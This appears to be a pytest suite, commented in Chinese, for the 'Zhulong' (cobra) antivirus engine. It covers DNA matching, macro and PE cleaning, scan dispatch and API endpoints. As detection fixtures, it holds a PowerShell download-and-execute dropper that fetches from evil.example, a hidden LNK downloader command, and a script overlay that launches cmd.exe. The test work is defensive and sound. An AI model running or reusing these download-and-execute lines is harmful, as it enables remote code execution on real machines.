"""烛龙（内部 key/包名兼容 cobra）反病毒引擎（第七引擎）回归测试：对象识别 / 调度 / DNA / HVM / 清毒副本 / API。"""
from __future__ import annotations

import io
import random
import zipfile
from pathlib import Path
from types import SimpleNamespace

import pytest

from dreamav.cobra import (
    COBRA_VERSION,
    CobraEngine,
    DNADatabase,
    clean_copy,
    clean_ooxml_macro_copy,
    extract_dna_fragments,
    hvm_capabilities,
    identify_object,
    summarize_vm_unpack,
)
from dreamav.config import load_config
from dreamav.engines import (
    DEFAULT_ENGINES,
    ENGINE_ORDER,
    available_engine_keys,
    build_detection_name,
    default_engine_keys,
    normalize_engine_selection,
)
from dreamav.scan.engine import ScanEngine
from dreamav.scan.verdict import Verdict

ROOT = Path(__file__).resolve().parent.parent
PE_SAMPLE = ROOT / "samples" / "attack_chain" / "bin" / "payload-host.exe"
ISOLATION_SAMPLES = Path(r"D:\360安全浏览器下载\隔离_20261204_224707\隔离")
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def _make_docm() -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>'
            '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>'
            '<Override PartName="/word/vbaData.xml" ContentType="application/vnd.ms-word.vbaData+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://x/document" Target="word/document.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "word/_rels/document.xml.rels",
            '<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://x/vbaProject" Target="vbaProject.bin"/>'
            '<Relationship Id="rId2" Type="http://x/styles" Target="styles.xml"/>'
            "</Relationships>",
        )
        zf.writestr("word/document.xml", "<w:document><w:body><w:p>Important report body</w:p></w:body></w:document>")
        zf.writestr("word/styles.xml", "<w:styles><w:style w:styleId='Normal'/></w:styles>")
        zf.writestr("word/media/image1.bin", bytes(range(256)) * 4)
        zf.writestr("word/vbaProject.bin", b"VBA-MACRO-PROJECT-DATA" * 32)
        zf.writestr("word/vbaData.xml", "<w:vbaData><w:docVars/></w:vbaData>")
    return buf.getvalue()


def _pseudo_random(seed: int, n: int = 4096) -> bytes:
    return random.Random(seed).randbytes(n)


# ---------------------------------------------------------------- 对象类型识别
def test_identify_object_content_first_and_mismatch(tmp_path: Path) -> None:
    assert PE_SAMPLE.is_file()
    pe = identify_object(PE_SAMPLE.read_bytes(), "payload-host.exe")
    assert pe.kind in ("pe32", "pe64", "dotnet")
    assert pe.executable and "hvm" in pe.dispatch and "dna" in pe.dispatch
    assert pe.attributes["pe_machine"]

    # 扩展名伪装：.pdf 实际是 PE
    fake = identify_object(PE_SAMPLE.read_bytes(), "invoice.pdf")
    assert fake.kind == pe.kind
    assert fake.attributes.get("extension_mismatch") is True
    assert fake.attributes.get("declared_extension") == ".pdf"

    docm = identify_object(_make_docm(), "report.docm")
    assert docm.kind == "ooxml_macro"
    assert docm.macro_capable and "macro" in docm.dispatch and "clean_macro" in docm.dispatch
    assert docm.attributes.get("vba_entries")

    ps = identify_object(b"$x = 'powershell -enc AAAA'; Invoke-Expression $x\n", "run.ps1")
    assert ps.kind == "script_ps1" and ps.script
    assert identify_object(b"", "empty.txt").kind == "empty"


# ---------------------------------------------------------------- DNA 数据库
def test_dna_learn_match_persist_remove_and_builtin(tmp_path: Path) -> None:
    db_path = tmp_path / "dna.json"
    db = DNADatabase(db_path)
    sample = _pseudo_random(101, 4096)
    learned = db.learn(sample, "Trojan.TestFamily", name="sample.bin", note="unit")
    assert learned["ok"] and learned["added_fragments"] >= 10 and learned["total_fragments"] >= 10
    assert db_path.is_file()

    hit = db.match(sample)
    assert hit["matched"] is True
    assert hit["verdict"] == "suspicious"
    assert 0.0 < hit["score"] <= 0.74
    top = hit["families"][0]
    assert top["family"] == "Trojan.TestFamily" and top["confidence"] >= 0.9

    # 变体：改少量字节仍能匹配
    variant = bytearray(sample)
    for idx in range(100, 160):
        variant[idx] ^= 0x5A
    hit2 = db.match(bytes(variant))
    assert hit2["matched"] is True and hit2["families"][0]["family"] == "Trojan.TestFamily"

    assert db.match(_pseudo_random(202, 4096))["matched"] is False

    # 内置 EICAR 种子可命中；删除内置家族后不再命中
    eic = db.match(EICAR)
    assert eic["matched"] and eic["families"][0]["family"] == "Test.EICAR"
    assert db.remove("Test.EICAR") is True
    assert db.match(EICAR)["matched"] is False

    # 持久化重载 + 删除学习家族
    db2 = DNADatabase(db_path)
    assert db2.match(sample)["matched"] is True
    assert db2.remove("Trojan.TestFamily") is True
    assert db2.remove("Trojan.TestFamily") is False
    assert DNADatabase(db_path).match(sample)["matched"] is False

    # 输入校验
    with pytest.raises(ValueError):
        db.learn(b"short", "Bad")
    with pytest.raises(ValueError):
        db.learn(sample, "   ")
    assert extract_dna_fragments(b"") == []


def test_dna_min_sample_coverage_guard(tmp_path: Path) -> None:
    db = DNADatabase(tmp_path / "dna.json")
    family = _pseudo_random(501, 4096)
    db.learn(family, "Trojan.Coverage")
    # 只有少量片段来自该家族、主体是随机数据：默认 30% 样本覆盖率应拒绝，放宽后才命中
    mixed = family[:512] + _pseudo_random(502, 8192)
    blocked = db.match(mixed)
    assert blocked["matched"] is False
    relaxed = db.match(mixed, min_sample_coverage=0.0)
    assert relaxed["matched"] is True
    assert relaxed["families"][0]["family"] == "Trojan.Coverage"


def test_dna_seed_family_matches_sparse_literals(tmp_path: Path) -> None:
    """在线 YARA 字面量种子家族：稀疏命中可匹配（不再要求 sample_coverage>=0.30），
    但仍需 hits>=4 且 family_coverage>=0.12；元数据持久化/重载后保持 seed 语义。"""
    import json

    chunks: list[bytes] = []
    tokens: list[str] = []
    sample_pool = b""
    seed = 900
    while len(tokens) < 5:
        lit = _pseudo_random(seed, 96)
        seed += 1
        lit_tokens = extract_dna_fragments(lit)
        if not lit_tokens:
            continue
        tok = lit_tokens[0]
        if tok in tokens:
            continue
        chunks.append(lit)
        tokens.append(tok)
        sample_pool = b"".join(chunks) + _pseudo_random(999, 2048)
    # 全样本中确认 5 个字面量片段都能被抽到
    sample_frags = set(extract_dna_fragments(sample_pool))
    seed_tokens = [t for t in tokens if t in sample_frags]
    assert len(seed_tokens) >= 5
    db_path = tmp_path / "dna.json"
    payload = {
        "version": 1,
        "families": {
            "Online.SeedTest": {
                "note": "unit seed",
                "kind": "seed",
                "origin": "Unit",
                "fragments": seed_tokens[:4],
                "samples": [],
            }
        },
    }
    db_path.write_text(json.dumps(payload), encoding="utf-8")
    db = DNADatabase(db_path)
    rows = {r["name"]: r for r in db.list_families()}
    assert rows["Online.SeedTest"].get("kind") == "seed"

    hit = db.match(sample_pool)
    assert hit["matched"] is True and hit["verdict"] == "suspicious"
    top = hit["families"][0]
    assert top["family"] == "Online.SeedTest" and top["kind"] == "seed"
    assert top["hits"] == 4 and top["family_coverage"] == 1.0
    assert top["sample_coverage"] < 0.30  # 证明走种子模式而不是整样本覆盖率
    assert 0.0 < hit["score"] <= 0.74

    # 同样数据若按普通基因组家族（无 kind=seed），30% 样本覆盖率守卫应拒绝
    plain = json.loads(json.dumps(payload))
    plain["families"]["Online.SeedTest"].pop("kind")
    plain_path = tmp_path / "plain.json"
    plain_path.write_text(json.dumps(plain), encoding="utf-8")
    assert DNADatabase(plain_path).match(sample_pool)["matched"] is False

    # 少一个字面量（hits=3）不构成种子家族命中
    three = chunks[0] + chunks[1] + chunks[2] + _pseudo_random(1001, 2048)
    p3 = tmp_path / "p3.json"
    p3.write_text(json.dumps(payload), encoding="utf-8")
    assert DNADatabase(p3).match(three)["matched"] is False

    # 其他学习写入触发 _save 后重载，seed 元数据与匹配语义仍在
    db.learn(_pseudo_random(1002, 2048), "Trojan.OtherSeedTest")
    db2 = DNADatabase(db_path)
    assert db2.match(sample_pool)["matched"] is True
    assert db2.match(sample_pool)["families"][0].get("kind") == "seed"


def test_dna_seed_four_hits_requires_half_family_coverage(tmp_path: Path) -> None:
    """4 次命中属于弱种子证据：家族覆盖率需 >=50%，避免大文件少量通用字面量误报。"""
    import json

    chunks: list[bytes] = []
    tokens: list[str] = []
    seed = 1200
    while len(tokens) < 20:
        lit = _pseudo_random(seed, 96)
        seed += 1
        lit_tokens = extract_dna_fragments(lit)
        if not lit_tokens:
            continue
        tok = lit_tokens[0]
        if tok in tokens:
            continue
        chunks.append(lit)
        tokens.append(tok)
    sample_pool = b"".join(chunks[:4]) + _pseudo_random(1299, 4096)
    sample_frags = set(extract_dna_fragments(sample_pool))
    hit_tokens = [t for t in tokens[:4] if t in sample_frags]
    assert len(hit_tokens) == 4
    assert not any(t in sample_frags for t in tokens[4:])

    weak = {
        "version": 1,
        "families": {
            "Online.WeakSeed": {
                "note": "unit weak seed",
                "kind": "seed",
                "origin": "Unit",
                "fragments": tokens,
                "samples": [],
            }
        },
    }
    weak_path = tmp_path / "weak.json"
    weak_path.write_text(json.dumps(weak), encoding="utf-8")
    db = DNADatabase(weak_path)
    assert db.match(sample_pool)["matched"] is False

    # 家族只有 8 个片段时 4 次命中即 50% 家族覆盖率，仍应匹配
    dense = json.loads(json.dumps(weak))
    dense["families"]["Online.WeakSeed"]["fragments"] = tokens[:8]
    dense_path = tmp_path / "dense.json"
    dense_path.write_text(json.dumps(dense), encoding="utf-8")
    res = DNADatabase(dense_path).match(sample_pool)
    assert res["matched"] is True
    assert res["families"][0]["hits"] == 4
    assert res["families"][0]["family_coverage"] == 0.5


def test_dna_recombine_reuses_fragments(tmp_path: Path) -> None:
    db = DNADatabase(tmp_path / "dna.json")
    a = _pseudo_random(301, 2048)
    b = _pseudo_random(302, 2048)
    db.learn(a, "Fam.A")
    db.learn(b, "Fam.B")
    merged = db.recombine(["Fam.A", "Fam.B"], "Fam.Merged", note="组合")
    assert merged["ok"] and merged["family"] == "Fam.Merged"
    res = db.match(a)
    assert res["matched"] and any(f["family"] == "Fam.Merged" for f in res["families"])
    with pytest.raises(ValueError):
        db.recombine(["No.Such"], "Fam.X")


# ---------------------------------------------------------------- 调度 / HVM
def test_dispatcher_macro_dna_and_repair_hint(tmp_path: Path) -> None:
    engine = CobraEngine(dna_path=tmp_path / "dna.json", clean_dir=tmp_path / "clean")
    docm = _make_docm()
    macro_info = {
        "attempted": True, "kind": "vba", "verdict": "malicious", "score": 0.9,
        "has_macro": True, "has_xlm": False, "autoexec": ["autoopen"],
        "risk": ["createobject", "shell"], "reasons": ["自动执行入口: autoopen"],
    }
    res = engine.analyze(docm, "report.docm", macro_info=macro_info)
    assert res["engine"] == "cobra" and res["version"] == COBRA_VERSION
    assert res["object"]["kind"] == "ooxml_macro"
    assert res["verdict"] == "malicious" and res["score"] >= 0.9
    assert res["repair"]["available"] is True
    assert res["repair"]["strategy"] == "strip-ooxml-vba"
    assert res["repair"]["auto_applied"] is False
    cores = {d["core"]: d["status"] for d in res["dispatch"]}
    assert cores["macro"] == "shared" and cores["dna"] == "ran" and cores["repair"] == "available"

    # DNA 命中最高只抬到可疑（0.74），不单独判恶意
    payload = _pseudo_random(401, 4096)
    engine.learn_bytes(payload, "Trojan.Sample", name="s.bin")
    dres = engine.analyze(payload, "s.bin")
    assert dres["verdict"] == "suspicious"
    assert 0.0 < dres["score"] <= 0.74
    dna_core = next(d for d in dres["dispatch"] if d["core"] == "dna")
    assert dna_core["status"] == "matched"


def test_dispatcher_hvm_shared_and_runner_candidate_dna(tmp_path: Path, monkeypatch) -> None:
    engine = CobraEngine(dna_path=tmp_path / "dna.json", clean_dir=tmp_path / "clean")
    pe = PE_SAMPLE.read_bytes()

    shared = engine.analyze(pe, "packed.exe", unpacked_info={
        "vm_unpack": {"attempted": True, "candidates": [
            {"kind": "memory-image", "size": 512, "sha256": "ab" * 32, "note": "stub"}
        ]},
    })
    assert shared["cores"]["hvm"]["reused"] is True
    assert shared["cores"]["hvm"]["candidate_count"] == 1
    assert next(d for d in shared["dispatch"] if d["core"] == "hvm")["status"] == "shared"

    cand = _pseudo_random(501, 4096)
    engine.learn_bytes(cand, "Trojan.HvmMemory", name="cand.bin")
    import dreamav.cobra.dispatcher as disp

    monkeypatch.setattr(disp, "hvm_suspicion", lambda data, hint=None: (True, ["test strong packer"]))
    calls: list[str] = []

    def runner(blob: bytes, hint: str) -> dict:
        calls.append(hint)
        return {
            "attempted": True,
            "_candidates": [{"data": cand, "kind": "memory-image", "note": "oep", "source": "hvm"}],
        }

    out = engine.analyze(pe, "packed.exe", hint="VMProtect", hvm_runner=runner)
    assert calls == ["VMProtect"]
    hvm = out["cores"]["hvm"]
    assert hvm["attempted"] and hvm["candidate_count"] == 1 and hvm["reused"] is False
    assert out["cores"]["dna"].get("candidate_matches")
    assert out["verdict"] == "suspicious" and out["score"] <= 0.74

    assert hvm_capabilities()["backend"].startswith("unicorn")
    summary = summarize_vm_unpack(None, {"attempted": True, "_candidates": [
        SimpleNamespace(data=b"abc", kind="memory-image", note="x", source="hvm")
    ]})
    assert summary["candidate_count"] == 1 and summary["candidates"][0]["has_bytes"] is True


# ---------------------------------------------------------------- 清毒副本
def test_ooxml_macro_clean_keeps_document_usable(tmp_path: Path) -> None:
    raw = _make_docm()
    out_dir = tmp_path / "cleaned"
    rep = clean_ooxml_macro_copy(raw, "report.docm", out_dir)
    assert rep["ok"] is True and rep["strategy"] == "strip-ooxml-vba"
    assert rep["verification"]["zip_valid"] and rep["verification"]["macro_removed"]
    assert rep["verification"]["preserved_byte_exact"] is True
    assert rep["removed_entries"] == ["word/vbaProject.bin", "word/vbaData.xml"]
    assert rep["removed_content_type_refs"] == 2
    assert rep["removed_rel_refs"] == 1
    out_path = Path(rep["output_path"])
    assert out_path.is_file() and out_path != out_dir

    with zipfile.ZipFile(out_path) as zf:
        names = set(zf.namelist())
        assert "word/vbaProject.bin" not in names and "word/vbaData.xml" not in names
        assert zf.read("word/document.xml") == b"<w:document><w:body><w:p>Important report body</w:p></w:body></w:document>"
        with zipfile.ZipFile(io.BytesIO(raw)) as orig:
            for keep in ("word/document.xml", "word/styles.xml", "word/media/image1.bin", "_rels/.rels"):
                assert zf.read(keep) == orig.read(keep)
        ct = zf.read("[Content_Types].xml").decode("utf-8")
        assert "vbaProject.bin" not in ct and "vbaData.xml" not in ct and "word/document.xml" in ct
        rels = zf.read("word/_rels/document.xml.rels").decode("utf-8")
        assert "vbaProject.bin" not in rels and "styles.xml" in rels

    # 二次清理：宏部件已不存在，不应再生成副本
    again = clean_ooxml_macro_copy(out_path.read_bytes(), "report.docm", out_dir)
    assert again["ok"] is False and "未发现 VBA 宏部件" in again["reason"]


def test_pe_overlay_clean_only_when_suspicious_and_copy_only(tmp_path: Path) -> None:
    pe = PE_SAMPLE.read_bytes()
    out_dir = tmp_path / "cleaned"
    infected = pe + b"<script>powershell CreateObject('WScript.Shell').Run('cmd.exe')</script>" + b"A" * 128
    rep = clean_copy(infected, "infected.exe", out_dir)
    assert rep["ok"] is True and rep["strategy"] == "strip-overlay-copy"
    assert rep["overlay_offset"] == len(pe) and rep["removed_bytes"] == len(infected) - len(pe)
    out = Path(rep["output_path"])
    assert out.read_bytes() == pe
    assert rep["verification"]["pe_valid"] and rep["verification"]["prefix_byte_exact"]

    # 普通附加数据（无内嵌 PE、无脚本/宏特征）拒绝剥离
    benign_overlay = clean_copy(pe + b"\x00" * 256, "benign-overlay.exe", out_dir)
    assert benign_overlay["ok"] is False and "拒绝" in benign_overlay["reason"]

    # 老式 OLE/RTF 明确不支持自动改写
    rtf = clean_copy(b"{\\rtf1\\objupdate{\\object\\objemb Word.Document}}", "legacy.doc", out_dir)
    assert rtf["ok"] is False and rtf["strategy"] == "unsupported"


@pytest.mark.skipif(not ISOLATION_SAMPLES.is_dir(), reason="本机隔离样本目录不存在")
def test_pe_infection_clean_repairs_host_and_is_verified(tmp_path: Path) -> None:
    """真实感染样本（Sality 类代码劫持 + 末节扩展）：清除病毒代码、还原宿主并复检。"""
    import hashlib

    from dreamav.cobra import clean_pe_infection_copy, inspect_pe_infection

    cases = [
        "VC_redist.x64.exe",       # msvc_cookie_hook + 末节 .rsrc→.reloc
        "Game.exe",                # tls_callback_hook
        "notification-helper.exe", # x64 import_thunk_hook
        "FinalAlert2SP.exe",       # seh_prolog_hook + 注入体位于扩展末节
        "360驱动大师_v2.0.0.1740_纯净版绿色单文件.exe",  # 带 overlay 残尾
    ]
    checked = 0
    for name in cases:
        src = ISOLATION_SAMPLES / name
        if not src.is_file():
            continue
        data = src.read_bytes()
        before = hashlib.sha256(data).hexdigest()
        info = inspect_pe_infection(data)
        assert info["detected"] is True and info["cleanable"] is True and info["section_repair"]
        rep = clean_pe_infection_copy(data, name, tmp_path / "cleaned")
        assert rep["ok"] is True and rep["strategy"] == "repair-pe-infection"
        assert rep["source_unchanged"] is True
        assert hashlib.sha256(src.read_bytes()).hexdigest() == before  # 原样本未被改动
        ver = rep["verification"]
        for key in ("pe_valid", "hook_restored", "injected_code_cleared",
                    "infection_absent", "header_consistent", "checksum_valid"):
            assert ver[key] is True, (name, key, ver)
        cleaned = Path(rep["output_path"]).read_bytes()
        assert inspect_pe_infection(cleaned)["detected"] is False
        checked += 1
    assert checked >= 1

    # Cobra 调度器：感染 PE 直接判恶意并给出 repair-pe-infection 建议
    vc = ISOLATION_SAMPLES / "VC_redist.x64.exe"
    if vc.is_file():
        eng = CobraEngine(clean_dir=tmp_path / "eng_cleaned")
        res = eng.analyze(vc.read_bytes(), vc.name)
        assert res["verdict"] == "malicious"
        assert res["cores"]["infection"]["detected"] is True
        assert res["repair"]["available"] is True
        assert res["repair"]["strategy"] == "repair-pe-infection"
        assert any(d["core"] == "infection" and d["status"] == "detected" for d in res["dispatch"])
        cleaned_rep = eng.clean_bytes(vc.read_bytes(), vc.name)
        assert cleaned_rep["ok"] is True and cleaned_rep["strategy"] == "repair-pe-infection"


def test_zhulong_brand_alias_and_detection_name() -> None:
    """对外品牌名已更名「烛龙」；内部 key 保持 cobra 兼容。"""
    assert DEFAULT_ENGINES["cobra"].display == "烛龙"
    assert DEFAULT_ENGINES["cobra"].role == "反病毒综合引擎"
    assert "烛龙" in DEFAULT_ENGINES["cobra"].note or "DNA" in DEFAULT_ENGINES["cobra"].note
    assert normalize_engine_selection(["烛龙"]) == ["cobra"]
    assert normalize_engine_selection(["zhulong"]) == ["cobra"]
    assert normalize_engine_selection(["cobra"]) == ["cobra"]
    assert build_detection_name("cobra") == "Zhulong:Trojan.Generic"
    assert build_detection_name("motif", via="cobra") == "Motif!Zhulong:Trojan.Generic"


# ---------------------------------------------------------------- 引擎注册 / 扫描集成 / API
def test_engine_registry_and_scan_integration(tmp_path: Path) -> None:
    assert "cobra" in ENGINE_ORDER
    # 烛龙第七引擎在可用列表、默认关闭（用户要求先不默认加入；仍可手动勾选或显式选择）
    assert "cobra" in available_engine_keys()
    assert "cobra" not in default_engine_keys()

    cfg = load_config()
    cfg.set("cache.enabled", False)
    cfg.set("cobra.dna_path", str(tmp_path / "dna.json"))
    cfg.set("cobra.clean_dir", str(tmp_path / "cleaned"))
    eng = ScanEngine(cfg, engines=["cobra"])
    info = eng.describe()
    cobra_info = next(e for e in info["engines"] if e["key"] == "cobra")
    assert cobra_info["loaded"] is True and cobra_info["status"] == "ready"
    # 2026-12-19：哈希/指纹扫描（烛鉴，key=hashes）正式纳入引擎注册表，共 8 项
    assert len(info["engines"]) == 8
    assert any(e["key"] == "hashes" for e in info["engines"])
    assert info["engine_selection"]["enabled"] == ["cobra"]

    # EICAR：烛龙 DNA 内置种子命中 → 可疑（不判恶意）+ Zhulong 检测名
    r_eic = eng.scan_bytes(EICAR, "eicar.txt")
    assert r_eic.verdict is Verdict.SUSPICIOUS
    assert r_eic.cobra and r_eic.cobra["cores"]["dna"]["matched"] is True
    assert r_eic.cobra.get("display_name") == "烛龙"
    assert r_eic.cobra.get("native_verdict") == "suspicious"
    assert r_eic.engines.get("cobra", 0) > 0
    assert r_eic.detection.startswith("Zhulong:")

    # PowerShell 下载+执行：调度脚本核心 → 可疑
    ps = (b"powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand SQBFAFgA\n"
          b"$c = New-Object System.Net.WebClient\n"
          b"$c.DownloadString('http://evil.example/p.ps1') | Invoke-Expression\n"
          b"Start-Process cmd.exe -ArgumentList '/c whoami'\n")
    r_ps = eng.scan_bytes(ps, "dropper.ps1")
    assert r_ps.verdict is Verdict.SUSPICIOUS
    assert r_ps.cobra["object"]["kind"] == "script_ps1"
    assert any(d["core"] == "script" and d["status"] == "ran" for d in r_ps.cobra["dispatch"])
    assert "cobra" in r_ps.engines

    r_clean = eng.scan_bytes(b"hello cobra harmless notes\n", "notes.txt")
    assert r_clean.verdict is Verdict.CLEAN and r_clean.cobra["verdict"] == "clean"

    # 显式关闭 cobra 时不加载、不参与
    eng_off = ScanEngine(cfg, engines=["hashes"])
    assert eng_off.cobra is None
    off_info = next(e for e in eng_off.describe()["engines"] if e["key"] == "cobra")
    assert off_info["loaded"] is False and off_info["status"] == "disabled"
    r_off = eng_off.scan_bytes(b"hello", "hello.txt")
    assert r_off.cobra is None


def test_shared_format_evidence_is_attributed_to_motif_not_zhulong(tmp_path: Path) -> None:
    """LNK 告警来自主扫描器格式链，烛龙复用结论不能再抢署名成 Zhulong。"""
    cfg = load_config()
    cfg.set("cache.enabled", False)
    cfg.set("cobra.dna_path", str(tmp_path / "dna.json"))
    cfg.set("cobra.clean_dir", str(tmp_path / "cleaned"))
    eng = ScanEngine(cfg, engines=["cobra"])
    command = (
        "powershell.exe -w hidden -nop -noni -exec bypass -c "
        "$w=New-Object Net.WebClient;"
        "$w.DownloadString('https://example.invalid/a.txt')"
    )
    data = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 64 + command.encode("utf-16-le")
    r = eng.scan_bytes(data, "invoice.lnk")
    assert r.verdict is Verdict.MALICIOUS
    assert r.detection.startswith("Motif:")
    assert not r.detection.startswith("Zhulong:")
    assert r.cobra and r.cobra.get("verdict") == "malicious"
    assert r.cobra.get("native_verdict") == "clean"


def test_webapi_cobra_endpoints_with_sandbox_runtime(tmp_path: Path) -> None:
    from dreamav.gui_web.api import WebApi

    api = WebApi(project_root=tmp_path)
    runtime = CobraEngine(dna_path=tmp_path / "data" / "cobra" / "dna.json",
                          clean_dir=tmp_path / "data" / "cobra" / "cleaned")
    api.engine = SimpleNamespace(cobra=runtime, enabled_engines={"cobra"})
    api._enh_data_dir = lambda: tmp_path / "data"  # type: ignore[method-assign]

    status = api.cobra_status()
    assert status["ok"] is True and status["hvm"]["available"] in (True, False)
    assert status["dna"]["families"] >= 1  # 内置 EICAR
    assert status["engine_loaded"] is True

    sample_path = tmp_path / "sample.bin"
    sample_path.write_bytes(_pseudo_random(601, 4096))
    learned = api.cobra_dna_learn(str(sample_path), "Trojan.API", "api test")
    assert learned["ok"] is True and learned["family"] == "Trojan.API"
    assert any(f["name"] == "Trojan.API" for f in learned["families"])

    inspected = api.cobra_inspect(str(sample_path))
    assert inspected["ok"] is True
    assert inspected["analysis"]["object"]["kind"] == "binary"
    dna_status = next(d for d in inspected["analysis"]["dispatch"] if d["core"] == "dna")
    assert dna_status["status"] == "matched"

    docm_path = tmp_path / "macro.docm"
    docm_path.write_bytes(_make_docm())
    cleaned = api.cobra_clean(str(docm_path))
    assert cleaned["ok"] is True and cleaned["strategy"] == "strip-ooxml-vba"
    assert Path(cleaned["output_path"]).is_file()
    assert docm_path.read_bytes() == _make_docm()  # 原文件未改动

    removed = api.cobra_dna_remove("Trojan.API")
    assert removed["ok"] is True and removed["removed"] is True
    assert api.cobra_dna_remove("Trojan.API")["ok"] is False
    assert api.cobra_dna_learn(str(tmp_path / "missing.bin"), "X")["ok"] is False
    assert api.cobra_clean(str(tmp_path / "missing.docm"))["ok"] is False